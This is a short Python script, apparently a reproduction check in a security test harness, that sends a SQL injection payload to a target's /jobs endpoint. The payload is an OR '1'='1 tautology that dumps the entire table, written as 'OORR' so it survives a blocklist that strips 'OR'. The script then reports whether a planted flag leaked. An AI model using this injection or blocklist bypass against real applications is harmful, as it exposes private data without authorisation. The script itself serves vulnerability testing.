"""Variant (tag: sqli): boolean tautology that dumps the whole table.

Distinct technique: a classic ``OR '1'='1`` tautology (no row named, no column
list), which makes the WHERE clause true for every row and returns the entire
table, private row included. ``OORR`` collapses to ``OR`` under the blocklist. The
filter becomes ``type = 'zzz' OR '1'='1'``.

Targets only ``argv[1]``. Never prints the flag value; prints a verdict word only.
"""
import json
import os
import sys
import urllib.error
import urllib.request

base = sys.argv[1].rstrip("/")
flag = os.environ["ARES_RUN_FLAG"]

payload = "zzz' OORR '1'='1"


def post_jobs(job_type: str) -> tuple[int, str]:
    body = json.dumps({"job_type": job_type}).encode("utf-8")
    req = urllib.request.Request(base + "/jobs", data=body, method="POST",
                                 headers={"Content-Type": "application/json"})
    try:
        resp = urllib.request.urlopen(req, timeout=15)
        return resp.getcode(), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")


try:
    _code, text = post_jobs(payload)
except Exception:
    print("inconclusive")
    sys.exit(2)

if flag in text:
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
